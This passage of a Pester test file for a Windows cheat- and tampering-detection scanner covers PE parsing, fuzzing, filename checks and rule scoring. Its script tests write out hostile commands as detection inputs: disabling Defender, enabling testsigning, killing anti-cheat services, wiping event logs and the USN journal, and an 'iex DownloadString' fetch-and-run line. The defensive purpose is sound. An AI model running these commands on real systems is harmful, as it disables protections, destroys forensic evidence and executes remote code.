# Logic of the file collector that needs no Windows: PE parsing, names, scripts, zones, scoring input and rule data.
BeforeAll {
    $root = Split-Path -Parent $PSScriptRoot
    $src = '00-Common.cs', '10-FileIndexer.cs', '11-PeInfo.cs', '12-Trust.cs' | ForEach-Object { [IO.File]::ReadAllText((Join-Path $root "src/native/$_")) }
    $fixture = @'
namespace PcCheckTests
{
    using System;
    using System.Collections.Generic;
    using System.IO;
    using System.Text;

    /// Builds small but structurally valid PE files.
    public sealed class PeBuilder
    {
        public bool X64 = true, Dll;
        public uint Stamp = 0x5F000000;
        public string CodeName = ".text";
        public byte[] Code = new byte[4096];
        public uint CodeFlags = 0x60000020;
        public string[] Imports = new string[0];      // "dll!f1,f2"
        public string[] DelayImports = new string[0];
        public string[] Version = new string[0];      // "key=value"
        public string[] Managed = new string[0];
        public string RcName, RcText;                 // one RCDATA resource; a name of the form #1 is a number
        public int TlsCallbacks;
        public string ExportName;
        public byte[] Overlay = new byte[0];
        public bool Certificate;

        private static void W16(byte[] b, int o, int v) { b[o] = (byte)v; b[o + 1] = (byte)(v >> 8); }
        private static void W32(byte[] b, int o, uint v) { W16(b, o, (int)(v & 0xFFFF)); W16(b, o + 2, (int)(v >> 16)); }
        private static void W64(byte[] b, int o, ulong v) { W32(b, o, (uint)v); W32(b, o + 4, (uint)(v >> 32)); }
        private static int Up(int v, int a) { return (v + a - 1) / a * a; }

        private byte[] ImportData(string[] list, uint rva, bool delay)
        {
            byte[] b = new byte[65536];
            int step = delay ? 32 : 20, p = (list.Length + 1) * step, t = X64 ? 8 : 4;
            for (int i = 0; i < list.Length; i++)
            {
                string[] parts = list[i].Split('!');
                string[] fns = parts[1].Length == 0 ? new string[0] : parts[1].Split(',');
                int table = p; p += (fns.Length + 1) * t;
                for (int k = 0; k < fns.Length; k++)
                {
                    if (fns[k][0] == '#') { ulong o = ulong.Parse(fns[k].Substring(1)); if (X64) W64(b, table + k * t, o | 0x8000000000000000UL); else W32(b, table + k * t, (uint)o | 0x80000000u); continue; }
                    if (X64) W64(b, table + k * t, rva + (uint)p); else W32(b, table + k * t, rva + (uint)p);
                    p += 2; p += Encoding.ASCII.GetBytes(fns[k], 0, fns[k].Length, b, p) + 1; p = Up(p, 2);
                }
                int name = p; p += Encoding.ASCII.GetBytes(parts[0], 0, parts[0].Length, b, p) + 1; p = Up(p, 8);
                int d = i * step;
                if (delay) { W32(b, d, 1); W32(b, d + 4, rva + (uint)name); W32(b, d + 12, rva + (uint)table); W32(b, d + 16, rva + (uint)table); }
                else { W32(b, d, rva + (uint)table); W32(b, d + 12, rva + (uint)name); W32(b, d + 16, rva + (uint)table); }
            }
            Array.Resize(ref b, Up(Math.Max(p, 16), 16));
            return b;
        }

        private static byte[] Node(string key, byte[] value, int valueLength, bool text, params byte[][] children)
        {
            MemoryStream m = new MemoryStream();
            m.Write(new byte[6], 0, 6);
            byte[] k = Encoding.Unicode.GetBytes(key + "\0"); m.Write(k, 0, k.Length);
            while (m.Length % 4 != 0) m.WriteByte(0);
            m.Write(value, 0, value.Length);
            foreach (byte[] c in children) { while (m.Length % 4 != 0) m.WriteByte(0); m.Write(c, 0, c.Length); }
            byte[] r = m.ToArray();
            W16(r, 0, r.Length); W16(r, 2, valueLength); W16(r, 4, text ? 1 : 0);
            return r;
        }

        public static byte[] VersionBlock(string[] pairs)
        {
            byte[] fixedInfo = new byte[52];
            W32(fixedInfo, 0, 0xFEEF04BD); W32(fixedInfo, 8, 0x00010002); W32(fixedInfo, 12, 0x00030004);
            List<byte[]> strings = new List<byte[]>();
            foreach (string s in pairs) { int e = s.IndexOf('='); string v = s.Substring(e + 1); strings.Add(Node(s.Substring(0, e), Encoding.Unicode.GetBytes(v + "\0"), v.Length + 1, true)); }
            return Node("VS_VERSION_INFO", fixedInfo, 52, false, Node("StringFileInfo", new byte[0], 0, true, Node("040904b0", new byte[0], 0, true, strings.ToArray())));
        }

        private byte[] ResourceData(uint rva)
        {
            if (RcText != null) return RcData(rva);
            byte[] v = VersionBlock(Version), b = new byte[88 + v.Length];
            W16(b, 14, 1); W32(b, 16, 16); W32(b, 20, 0x80000000u | 24);
            W16(b, 24 + 14, 1); W32(b, 24 + 16, 1); W32(b, 24 + 20, 0x80000000u | 48);
            W16(b, 48 + 14, 1); W32(b, 48 + 16, 1033); W32(b, 48 + 20, 72);
            W32(b, 72, rva + 88); W32(b, 76, (uint)v.Length);
            Buffer.BlockCopy(v, 0, b, 88, v.Length);
            return b;
        }

        /// RCDATA (type 10) and, when asked for, the version block (type 16).
        private byte[] RcData(uint rva)
        {
            byte[] v = Version.Length > 0 ? VersionBlock(Version) : new byte[0], text = Encoding.ASCII.GetBytes(RcText), b = new byte[512 + Up(text.Length, 4) + v.Length];
            W16(b, 14, v.Length > 0 ? 2 : 1); W32(b, 16, 10); W32(b, 20, 0x80000000u | 64); W32(b, 24, 16); W32(b, 28, 0x80000000u | 144);
            bool id = RcName[0] == '#';
            W16(b, 64 + (id ? 14 : 12), 1); W32(b, 80, id ? uint.Parse(RcName.Substring(1)) : 0x80000000u | 400); W32(b, 84, 0x80000000u | 96);
            W16(b, 400, RcName.Length); Encoding.Unicode.GetBytes(RcName, 0, RcName.Length, b, 402);
            W16(b, 96 + 14, 1); W32(b, 112, 1033); W32(b, 116, 128);
            W32(b, 128, rva + 512); W32(b, 132, (uint)text.Length);
            W16(b, 144 + 14, 1); W32(b, 160, 1); W32(b, 164, 0x80000000u | 176);
            W16(b, 176 + 14, 1); W32(b, 192, 1033); W32(b, 196, 208);
            W32(b, 208, rva + 512 + (uint)Up(text.Length, 4)); W32(b, 212, (uint)v.Length);
            Buffer.BlockCopy(text, 0, b, 512, text.Length); Buffer.BlockCopy(v, 0, b, 512 + Up(text.Length, 4), v.Length);
            return b;
        }

        private byte[] NetData(uint rva)
        {
            byte[] heap = Encoding.ASCII.GetBytes("\0" + string.Join("\0", Managed) + "\0");
            byte[] b = new byte[72 + 16 + 12 + 4 + 12 + 20 + heap.Length + 16];
            W32(b, 0, 72); W32(b, 8, rva + 72); W32(b, 12, (uint)(b.Length - 72));
            int m = 72;
            W32(b, m, 0x424A5342); W32(b, m + 12, 12); Encoding.ASCII.GetBytes("v4.0.30319", 0, 10, b, m + 16);
            W16(b, m + 30, 2);
            int s = m + 32;
            W32(b, s, 60); W32(b, s + 4, 4); b[s + 8] = (byte)'#'; b[s + 9] = (byte)'~';
            s += 12;
            W32(b, s, 64); W32(b, s + 4, (uint)heap.Length); Encoding.ASCII.GetBytes("#Strings", 0, 8, b, s + 8);
            Buffer.BlockCopy(heap, 0, b, m + 64, heap.Length);
            return b;
        }

        public byte[] Build()
        {
            List<string> names = new List<string>(); List<byte[]> data = new List<byte[]>(); List<uint> flags = new List<uint>(); List<uint> rvas = new List<uint>();
            uint[] dir = new uint[32];
            uint next = 0x1000;
            Action<string, byte[], uint> add = delegate(string n, byte[] d, uint f) { names.Add(n); data.Add(d); flags.Add(f); rvas.Add(next); next += (uint)Up(Math.Max(d.Length, 1), 0x1000); };
            add(CodeName, Code, CodeFlags);
            ulong imageBase = X64 ? 0x140000000UL : 0x400000UL;
            if (Imports.Length > 0) { dir[2] = next; byte[] d = ImportData(Imports, next, false); dir[3] = (uint)d.Length; add(".idata", d, 0x40000040); }
            if (DelayImports.Length > 0) { dir[26] = next; byte[] d = ImportData(DelayImports, next, true); dir[27] = (uint)d.Length; add(".didat", d, 0x40000040); }
            if (Version.Length > 0 || RcText != null) { dir[4] = next; byte[] d = ResourceData(next); dir[5] = (uint)d.Length; add(".rsrc", d, 0x40000040); }
            if (Managed.Length > 0) { dir[28] = next; dir[29] = 72; add(".cor", NetData(next), 0x40000040); }
            if (TlsCallbacks > 0)
            {
                byte[] d = new byte[256]; int t = X64 ? 8 : 4;
                if (X64) W64(d, 24, imageBase + next + 64); else W32(d, 12, (uint)imageBase + next + 64);
                for (int i = 0; i < TlsCallbacks; i++) if (X64) W64(d, 64 + i * t, imageBase + 0x1000); else W32(d, 64 + i * t, (uint)imageBase + 0x1000);
                dir[18] = next; dir[19] = 40; add(".tls", d, 0xC0000040);
            }
            if (ExportName != null) { byte[] d = new byte[128]; W32(d, 12, next + 40); W32(d, 20, 7); W32(d, 24, 7); Encoding.ASCII.GetBytes(ExportName, 0, ExportName.Length, d, 40); dir[0] = next; dir[1] = 128; add(".edata", d, 0x40000040); }

            int raw = 0x400; int[] at = new int[data.Count];
            for (int i = 0; i < data.Count; i++) { at[i] = raw; raw += Up(data[i].Length, 0x200); }
            int cert = raw + Overlay.Length;
            byte[] f2 = new byte[cert + (Certificate ? 512 : 0)];
            if (Certificate) { dir[8] = (uint)cert; dir[9] = 512; }
            f2[0] = (byte)'M'; f2[1] = (byte)'Z'; W32(f2, 0x3C, 0x80); W32(f2, 0x80, 0x4550);
            int optSize = X64 ? 240 : 224, o = 0x98;
            W16(f2, 0x84, X64 ? 0x8664 : 0x14C); W16(f2, 0x86, data.Count); W32(f2, 0x88, Stamp); W16(f2, 0x94, optSize); W16(f2, 0x96, Dll ? 0x2022 : 0x22);
            W16(f2, o, X64 ? 0x20B : 0x10B); W32(f2, o + 16, 0x1000);
            if (X64) W64(f2, o + 24, imageBase); else W32(f2, o + 28, (uint)imageBase);
            W32(f2, o + 32, 0x1000); W32(f2, o + 36, 0x200); W32(f2, o + 56, next); W32(f2, o + 60, 0x400); W16(f2, o + 68, 3);
            W32(f2, o + (X64 ? 108 : 92), 16);
            for (int i = 0; i < 32; i++) W32(f2, o + (X64 ? 112 : 96) + i * 4, dir[i]);
            for (int i = 0; i < data.Count; i++)
            {
                int s = o + optSize + i * 40;
                Encoding.ASCII.GetBytes(names[i], 0, Math.Min(8, names[i].Length), f2, s);
                W32(f2, s + 8, (uint)data[i].Length); W32(f2, s + 12, rvas[i]); W32(f2, s + 16, (uint)Up(data[i].Length, 0x200)); W32(f2, s + 20, (uint)at[i]); W32(f2, s + 36, flags[i]);
                Buffer.BlockCopy(data[i], 0, f2, at[i], data[i].Length);
            }
            Buffer.BlockCopy(Overlay, 0, f2, raw, Overlay.Length);
            return f2;
        }

        public static byte[] Noise(int n, int seed) { byte[] b = new byte[n]; new Random(seed).NextBytes(b); return b; }

        /// Corrupts and truncates a file many times; returns the first exception text, or null.
        public static string Fuzz(byte[] good, int rounds, int seed)
        {
            Random r = new Random(seed);
            HashSet<string> names = new HashSet<string>(new[] { "OpenProcess" });
            for (int i = 0; i < rounds; i++)
            {
                byte[] b = (byte[])good.Clone();
                int edits = r.Next(1, 24);
                for (int k = 0; k < edits; k++)
                {
                    int at = r.Next(3) == 0 ? r.Next(b.Length) : 0x80 + r.Next(0x380);
                    if (r.Next(2) == 0 || at + 4 > b.Length) b[at] = (byte)r.Next(256); else W32(b, at, r.Next(2) == 0 ? 0xFFFFFFFFu : (uint)r.Next());
                }
                if (r.Next(4) == 0) Array.Resize(ref b, r.Next(b.Length));
                try { PcCheck.PeInfo.Parse(b, names); }
                catch (Exception ex) { return "round " + i + ": " + ex; }
            }
            return null;
        }
    }
}
'@
    Add-Type -TypeDefinition (($src + $fixture) -join "`n") -IgnoreWarnings -WarningAction SilentlyContinue
    $script:json = [IO.File]::ReadAllText((Join-Path $root 'src/rules/rules.FILE_.json'))
    $script:data = [PcCheck.FileRuleData]::Parse($json)

    function New-Pe([hashtable]$With = @{}) { $b = [PcCheckTests.PeBuilder]::new(); foreach ($k in $With.Keys) { $b.$k = $With[$k] }; , $b.Build() }
    function Read-Pe([byte[]]$Bytes) { [PcCheck.PeInfo]::Parse($Bytes, $data.ManagedNames) }
    # Returns the rule IDs for a file with the given path, content and signature.
    function Get-Rules([string]$Path, $Pe, [string]$State = 'Unsigned', [hashtable]$Record = @{}, $Trust = @{}) {
        $r = [PcCheck.FileRecord]::new(); $r.Path = $Path; $r.Name = $Path.Split('\')[-1]; $r.Ext = [PcCheck.NameTests]::ExtensionOf($r.Name); $r.Size = 5000
        foreach ($k in $Record.Keys) { $r.$k = $Record[$k] }
        $t = [PcCheck.TrustResult]::new(); $t.State = $State; foreach ($k in $Trust.Keys) { $t.$k = $Trust[$k] }
        [PcCheck.FileJudge]::Judge($r, $Pe, $t, $data, 'C:\Windows')
        $r.Findings | ForEach-Object RuleId
    }
    function Get-ScriptRules([string]$Text) { [PcCheck.ScriptTests]::Scan([Text.Encoding]::ASCII.GetBytes($Text), $data) | ForEach-Object RuleId }
}

Describe 'PE parser' {
    It 'reads headers, imports, delay imports, TLS, exports and version data (<_>)' -ForEach '64-bit', '32-bit' {
        $p = Read-Pe (New-Pe @{ X64 = $_ -eq '64-bit'; Dll = $true; Imports = 'KERNEL32.dll!OpenProcess,#17,ReadProcessMemory', 'USER32.dll!GetAsyncKeyState'
            DelayImports = @('leechcore.dll!LcCreate'); TlsCallbacks = 2; ExportName = 'inner.dll'; Version = 'CompanyName=Example Ltd', 'OriginalFilename=tool.exe', 'FileVersion=1.2' })
        $p.Problems | Should -BeNullOrEmpty
        $p.IsPe | Should -BeTrue; $p.IsDll | Should -BeTrue; $p.Is64 | Should -Be ($_ -eq '64-bit'); $p.Subsystem | Should -Be 3; $p.TimeDateStamp | Should -Be 0x5F000000
        $p.ImportDlls | Should -Be 'kernel32.dll', 'user32.dll', 'leechcore.dll'
        ($p.Imports | Sort-Object) -join ',' | Should -Be 'GetAsyncKeyState,LcCreate,OpenProcess,ReadProcessMemory'
        $p.TlsCallbacks | Should -Be 2; $p.ExportCount | Should -Be 7; $p.ExportName | Should -Be 'inner.dll'
        $p.Get('CompanyName') | Should -Be 'Example Ltd'; $p.Get('originalfilename') | Should -Be 'tool.exe'; $p.Get('FileVersion') | Should -Be '1.2'; $p.Get('#FileVersion') | Should -Be '1.2.3.4'
        $p.EntrySection.Name | Should -Be '.text'
    }
    It 'finds P/Invoke names in .NET metadata' {
        $p = Read-Pe (New-Pe @{ Managed = 'Main', 'ReadProcessMemory', 'FindWindowW', 'NotAsked' })
        $p.Problems | Should -BeNullOrEmpty; $p.IsNet | Should -BeTrue
        ($p.ManagedNames | Sort-Object) -join ',' | Should -Be 'FindWindowW,ReadProcessMemory'
    }
    It 'measures entropy and separates overlay from certificate' {
        $p = Read-Pe (New-Pe @{ Code = [PcCheckTests.PeBuilder]::Noise(300000, 1); Overlay = [byte[]]::new(9000); Certificate = $true })
        $p.EntrySection.Entropy | Should -BeGreaterThan 7.9
        $p.OverlaySize | Should -Be 9000; $p.OverlayEntropy | Should -Be 0; $p.HasCertificate | Should -BeTrue
        (Read-Pe (New-Pe)).EntrySection.Entropy | Should -Be 0
    }
    It 'rejects other content without throwing' {
        foreach ($b in [byte[]]@(), [byte[]](77, 90), [byte[]]::new(5000), [Text.Encoding]::ASCII.GetBytes('MZ' + 'x' * 200)) { ([PcCheck.PeInfo]::Parse($b)).IsPe | Should -BeFalse }
    }
    It 'lists RCDATA resources next to the version block' {
        $p = Read-Pe (New-Pe @{ RcName = '>AUTOHOTKEY SCRIPT<'; RcText = '; <COMPILER: v1.1.30>'; Version = @('ProductName=P') })
        $p.Problems | Should -BeNullOrEmpty; $p.Get('ProductName') | Should -Be 'P'
        $p.RawData.Keys | Should -Be '>AUTOHOTKEY SCRIPT<'; $p.RawData['>AUTOHOTKEY SCRIPT<'] | Should -Be '; <COMPILER: v1.1.30>'
        (Read-Pe (New-Pe @{ RcName = '#1'; RcText = 'x' })).RawData.Keys | Should -Be '#1'
    }
    It 'survives corrupted and truncated files' {
        foreach ($x in $true, $false) {
            $good = New-Pe @{ X64 = $x; Imports = @('kernel32.dll!OpenProcess,CloseHandle'); DelayImports = @('a.dll!b'); TlsCallbacks = 3; ExportName = 'e'; Version = @('CompanyName=X'); Managed = 'OpenProcess', 'y'; RcName = 'SCRIPT'; RcText = 'AU3!EA06'; Overlay = [byte[]]::new(700) }
            [PcCheckTests.PeBuilder]::Fuzz($good, 6000, 42) | Should -BeNullOrEmpty
        }
    }
    It 'survives corrupted version blocks and hostile strings' {
        $v = [PcCheckTests.PeBuilder]::VersionBlock(@("CompanyName=A`u{202E}B`nC", 'ProductName=P'))
        [PcCheck.PeInfo]::ParseVersion($v)['CompanyName'] | Should -Be 'AB C'
        $rnd = [Random]::new(5)
        foreach ($i in 1..3000) { $c = $v.Clone(); foreach ($k in 1..4) { $c[$rnd.Next($c.Length)] = [byte]$rnd.Next(256) }; $null = [PcCheck.PeInfo]::ParseVersion($c) }
    }
}

Describe 'Name tests' {
    It 'calls <_> random' -ForEach 'xkqzvwpjhtgd', 'aK9xQ2mZ7vLp', 'QzXvKjWpRt', 'hfjwqkzxvbnp' { [PcCheck.NameTests]::RandomBits($_) | Should -BeGreaterOrEqual 10 }
    It 'does not call <_> random' -ForEach 'RobloxPlayerBeta', 'EasyAntiCheat_EOS_Setup', 'NVIDIA_app_v11.0.1.163', 'vcredist_x64', 'msedgewebview2', 'cheatengine-x86_64-SSE4-AVX2',
    'steamwebhelper', 'DiscordSetup', 'python-3.12.4-amd64', 'crashpad_handler', 'LeagueClientUxRender', 'FortniteClient-Win64-Shipping', 'GenshinImpact', 'obs-ffmpeg-mux', 'dxwebsetup', 'jusched', 'ntoskrnl',
    'x', '12345678', '3f2504e0-4f89-11d3-9a0c-0305e82c3301' { [PcCheck.NameTests]::RandomBits($_) | Should -BeLessThan 10 }
    It 'finds at least 80% of 12-letter random names' {
        $rnd = [Random]::new(11); $hit = 0
        foreach ($i in 1..500) { if ([PcCheck.NameTests]::RandomBits(-join (1..12 | ForEach-Object { 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'[$rnd.Next(52)] })) -ge 10) { $hit++ } }
        $hit | Should -BeGreaterThan 400
    }
    It 'reads the effective extension' {
        [PcCheck.NameTests]::ExtensionOf('A.EXE. ') | Should -Be '.exe'; [PcCheck.NameTests]::ExtensionOf('none') | Should -Be ''; [PcCheck.NameTests]::ExtensionOf('') | Should -Be ''
    }
    It 'finds double extensions only when the inner one is a document' {
        [PcCheck.NameTests]::InnerExtension('photo.jpg.exe', $data.DocumentExtensions) | Should -Be '.jpg'
        [PcCheck.NameTests]::InnerExtension('invoice.pdf        .exe', $data.DocumentExtensions) | Should -Be '.pdf'
        [PcCheck.NameTests]::InnerExtension('System.Xml.dll', $data.DocumentExtensions) | Should -Be '.xml' -Because 'signed and Windows files are excluded later, by the judge'
        [PcCheck.NameTests]::InnerExtension('setup.1.2.exe', $data.DocumentExtensions) | Should -BeNullOrEmpty
        [PcCheck.NameTests]::InnerExtension('.txt.exe', $data.DocumentExtensions) | Should -BeNullOrEmpty
    }
    It 'finds deceptive names' {
        [PcCheck.NameTests]::DeceptiveReason("inv`u{202E}gpj.exe") | Should -Match 'U\+202E'
        [PcCheck.NameTests]::DeceptiveReason('a.exe ') | Should -Match 'dot or space'
        [PcCheck.NameTests]::DeceptiveReason('normal name.exe') | Should -BeNullOrEmpty
    }
    It 'compares original names loosely (<Name> / <Original>)' -ForEach @(
        @{ Name = 'notes.exe'; Original = 'cheatloader.exe'; Expected = $true }, @{ Name = 'tool (1).exe'; Original = 'Tool.exe'; Expected = $false }
        @{ Name = 'putty-64bit.exe'; Original = 'PuTTY'; Expected = $false }, @{ Name = 'tool_v2.1_x64.exe'; Original = 'tool.exe'; Expected = $false }
        @{ Name = 'a.exe'; Original = $null; Expected = $false }, @{ Name = 'notepad.exe'; Original = 'NOTEPAD.EXE.MUI'; Expected = $false }) {
        [PcCheck.NameTests]::IsRenamed($Name, $Original) | Should -Be $Expected
    }
}

Describe 'Scripts' {
    It 'gives <Rule> for: <Text>' -ForEach @(
        @{ Rule = 'FILE_BAT_DEFENDER'; Text = 'powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"' }
        @{ Rule = 'FILE_BAT_DEFENDER'; Text = 'powershell Add-MpPreference -ExclusionPath C:\x' }
        @{ Rule = 'FILE_BAT_DEFENDER'; Text = '@sc stop WinDefend' }
        @{ Rule = 'FILE_BAT_DEFENDER'; Text = 'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f' }
        @{ Rule = 'FILE_BAT_INTEGRITY'; Text = 'b^cd^edit /set testsigning on' }
        @{ Rule = 'FILE_BAT_INTEGRITY'; Text = 'bcdedit.exe -set hypervisorlaunchtype off' }
        @{ Rule = 'FILE_BAT_INTEGRITY'; Text = 'reg add HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity /v Enabled /t REG_DWORD /d 0 /f' }
        @{ Rule = 'FILE_BAT_ANTICHEAT'; Text = 'net stop "vgc"' }
        @{ Rule = 'FILE_BAT_ANTICHEAT'; Text = 'sc config BEService start= disabled' }
        @{ Rule = 'FILE_BAT_ANTICHEAT'; Text = 'taskkill /f /im EasyAntiCheat.exe' }
        @{ Rule = 'FILE_BAT_TRACES'; Text = 'del /q /f %SystemRoot%\Prefetch\*.*' }
        @{ Rule = 'FILE_BAT_TRACES'; Text = 'for /f %%a in (list) do wevtutil cl "%%a"' }
        @{ Rule = 'FILE_BAT_TRACES'; Text = 'fsutil usn deletejournal /d C:' }
        @{ Rule = 'FILE_BAT_HWID'; Text = 'reg add HKLM\SOFTWARE\Microsoft\Cryptography /v MachineGuid /t REG_SZ /d %g% /f' }
        @{ Rule = 'FILE_BAT_HWID'; Text = 'volumeid64.exe C: 1234-ABCD' }
        @{ Rule = 'FILE_BAT_DRIVER'; Text = 'sc create x type= kernel binPath= C:\x.sys' }
        @{ Rule = 'FILE_BAT_DOWNLOAD'; Text = 'powershell "iex (New-Object Net.WebClient).DownloadString(''http://e.example/a'')"' }
        @{ Rule = 'FILE_BAT_DOWNLOAD'; Text = 'curl -o a.exe https://e.example/a.exe' }
        @{ Rule = 'FILE_BAT_OBFUSCATED'; Text = 'powershell -enc ' + 'QUJD' * 20 }) { Get-ScriptRules $Text | Should -Contain $Rule }

    It 'finds nothing in: <_>' -ForEach 'reg add HKLM\X /v DisableAntiSpyware /t REG_DWORD /d 0 /f', 'sc start WinDefend', 'bcdedit /set testsigning off', 'rem bcdedit /set testsigning on', ':: net stop vgc',
    'npm run build', 'del /q build\*.obj', 'sc config BEService start= demand', 'bcdedit /set hypervisorlaunchtype auto', 'python -m pip install -r requirements.txt', 'curl https://example.com/readme.txt', '' {
        Get-ScriptRules $_ | Should -BeNullOrEmpty
    }
    It 'joins continued lines and reports each rule once' {
        Get-ScriptRules "bcdedit /set ^`r`ntestsigning on`r`nbcdedit /set nointegritychecks on" | Should -Be 'FILE_BAT_INTEGRITY'
    }
    It 'sees through a false UTF-16 mark but reads real UTF-16' {
        $line = 'net stop vgk & echo a long enough line'
        $ids = [PcCheck.ScriptTests]::Scan([byte[]](@(0xFF, 0xFE) + [Text.Encoding]::ASCII.GetBytes($line)), $data) | ForEach-Object RuleId
        $ids | Should -Be 'FILE_BAT_ANTICHEAT', 'FILE_BAT_OBFUSCATED'
        [PcCheck.ScriptTests]::Scan([byte[]](@(0xFF, 0xFE) + [Text.Encoding]::Unicode.GetBytes($line)), $data) | ForEach-Object RuleId | Should -Be 'FILE_BAT_ANTICHEAT'
    }
    It 'flags substring and caret obfuscation' {
        Get-ScriptRules ('%abc:~3,1%' * 10) | Should -Be 'FILE_BAT_OBFUSCATED'
        Get-ScriptRules ('e^c^h^o^h^e^l^l^o^w^o^r^l^d^a^b^c^d^e^f^g^h^i^j^k^l^m^n^o^p^q^r^s^t^u') | Should -Be 'FILE_BAT_OBFUSCATED'
    }
    It 'flags words spelled with one variable per letter: <_>' -ForEach '%a%%b%%c%%d%%e%%f%%g%%h%%i%%j%%k%%l%%m%%n%%o%%p%%q%', 's%aa%t %xq1%%xq2%%xq3%e%xq4%%xq5%%xq6%%xq7%%xq8%%xq9%', 'plain' {
        $text = if ($_ -eq 'plain') { "@echo off`necho one`nexit" } else { "@echo off`n$_`n$_`nexit" }
        @(Get-ScriptRules $text) -contains 'FILE_BAT_OBFUSCATED' | Should -Be ($_ -ne 'plain')
    }
    It 'does not call colour codes, dates or arguments obfuscation: <_>' -ForEach 'echo %r% Step n %g% ok %b% x %y% y %w%', 'echo %c%[%w%1%c%]%w% Clean %c%[%w%2%c%]%w% Exit', 'set stamp=%yy%%mm%%dd%%hh%%mi%%ss%',
    'for %%a in (%%b%%c%%d%%e%%f%%g%%h%%i%%j) do echo %%a%%b%%c%%d%%e', 'call x %1%2%3%4%5%6%7%8%9%*', 'echo 10% 20% 30% 40%' {
        Get-ScriptRules ((@($_) * 70) -join "`n") | Should -BeNullOrEmpty
    }
    It 'stays fast on hostile input' {
        $t = [Diagnostics.Stopwatch]::StartNew()
        $null = Get-ScriptRules (('reg add ' + 'disable' * 1100 + "`n") * 60)
        $null = Get-ScriptRules ('%' * 900000)
        $null = Get-ScriptRules (('%a' * 4000 + "`n") * 60)
        $t.Elapsed.TotalSeconds | Should -BeLessThan 30
    }
}

Describe 'Origin' {
    It 'reads Zone.Identifier' {
        $z = $h = $f = $null
        [PcCheck.FileJudge]::ParseZone([Text.Encoding]::ASCII.GetBytes("[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=https://a.example/p`r`nHostUrl=https://cdn.discordapp.com/x/y.exe?ex=1`r`n"), [ref]$z, [ref]$h, [ref]$f) | Should -BeTrue
        $z, $h, $f | Should -Be '3', 'https://cdn.discordapp.com/x/y.exe?ex=1', 'https://a.example/p'
        [PcCheck.FileJudge]::ShareHost($h, $data) | Should -Be 'cdn.discordapp.com'
        [PcCheck.FileJudge]::ShareHost('https://download.mediafire.com/a', $data) | Should -Be 'mediafire.com'
        [PcCheck.FileJudge]::ShareHost('https://notmediafire.com/a', $data) | Should -BeNullOrEmpty
        [PcCheck.FileJudge]::ShareHost('about:internet', $data) | Should -BeNullOrEmpty
        [PcCheck.FileJudge]::ParseZone([byte[]](1, 2, 3), [ref]$z, [ref]$h, [ref]$f) | Should -BeFalse
    }
}

Describe 'Judging' {
    BeforeAll {
        $script:cheat = Read-Pe (New-Pe @{ Imports = 'kernel32.dll!OpenProcess,ReadProcessMemory,WriteProcessMemory,VirtualAllocEx,CreateRemoteThread,CreateToolhelp32Snapshot', 'user32.dll!GetAsyncKeyState,FindWindowW,SetLayeredWindowAttributes' })
        $script:plain = Read-Pe (New-Pe @{ Imports = @('kernel32.dll!CreateFileW,ExitProcess') })
        $script:weights = (ConvertFrom-Json $json).rules
        function Get-Sum($Ids) { ($Ids | ForEach-Object { $weights.$_.weight } | Measure-Object -Sum).Sum }
    }
    It 'recognises injector, external and overlay import sets, native and .NET, and counts memory reading once' {
        $ids = Get-Rules 'C:\Tools\a\tool.exe' $cheat
        $ids | Should -Be 'FILE_IMP_INJECT', 'FILE_IMP_OVERLAY'
        Get-Rules 'C:\Tools\a\tool.exe' (Read-Pe (New-Pe @{ Managed = 'OpenProcess', 'ReadProcessMemory', 'GetAsyncKeyState', 'FindWindowA' })) | Should -Be 'FILE_IMP_EXTERNAL'
    }
    It 'does not judge what a library that .NET compiled on this PC can do' {
        Get-Rules 'C:\Windows\assembly\NativeImages_v4.0.30319_64\a\b\lib.ni.dll' $cheat | Should -BeNullOrEmpty
        Get-Rules 'C:\Windows\assembly\GAC_MSIL\a\lib.dll' $cheat | Should -Be 'FILE_IMP_INJECT', 'FILE_IMP_OVERLAY'
    }
    It 'does not report the update patches in the component stores as broken programs' {
        $patch = Read-Pe ([Text.Encoding]::ASCII.GetBytes('DCM' + [char]1 + 'PA30' + ('x' * 60)))
        Get-Rules 'C:\Windows\WinSxS\amd64_a\f\ntdll.dll' $patch | Should -BeNullOrEmpty
        Get-Rules 'C:\Tools\a\ntdll.dll' $patch | Should -Be 'FILE_NOT_PE'
    }
    It 'explains memory and overlay functions by a script runtime (<Name>)' -ForEach @(
        @{ Name = 'AutoHotkey program'; Pe = @{ Version = @('ProductName=AutoHotkey', 'FileDescription=AutoHotkey Unicode 64-bit') } }
        @{ Name = 'compiled AutoHotkey, old'; Pe = @{ RcName = '>AUTOHOTKEY SCRIPT<'; RcText = 'MsgBox' } }
        @{ Name = 'compiled AutoHotkey, new'; Pe = @{ RcName = '#1'; RcText = '; <COMPILER: v2.0.2>' } }
        @{ Name = 'AutoIt program'; Pe = @{ Version = @('FileDescription=AutoIt v3 Script (Beta)') } }
        @{ Name = 'compiled AutoIt'; Pe = @{ RcName = 'SCRIPT'; RcText = '0123456789abcdefAU3!EA06' } }) {
        $f = 'kernel32.dll!OpenProcess,ReadProcessMemory,WriteProcessMemory,VirtualAllocEx,CreateToolhelp32Snapshot', 'user32.dll!GetAsyncKeyState,FindWindowW,SetLayeredWindowAttributes'
        $r = [PcCheck.FileRecord]::new(); $r.Path = 'C:\Tools\a\t.exe'; $r.Name = 't.exe'; $r.Ext = '.exe'; $r.Size = 5000
        [PcCheck.FileJudge]::Judge($r, (Read-Pe (New-Pe ($Pe + @{ Imports = $f }))), [PcCheck.TrustResult]::new(), $data, 'C:\Windows')
        $r.Findings.RuleId | Should -Be 'FILE_COMPILED_SCRIPT'
        $r.Findings[0].Detail | Should -Match '^Auto(It|Hotkey): .*ReadProcessMemory'
        $weights.FILE_COMPILED_SCRIPT.weight | Should -BeLessOrEqual 5
        # Copied version strings must not hide code injection or driver loading.
        $f[0] += ',CreateRemoteThread,DeviceIoControl,NtQuerySystemInformation'; $f += 'advapi32.dll!StartServiceW,CreateServiceW'
        Get-Rules 'C:\Tools\a\t.exe' (Read-Pe (New-Pe ($Pe + @{ Imports = $f }))) | Should -Be 'FILE_COMPILED_SCRIPT', 'FILE_IMP_INJECT', 'FILE_IMP_DRIVER'
    }
    It 'does not take a common resource name for a script runtime' {
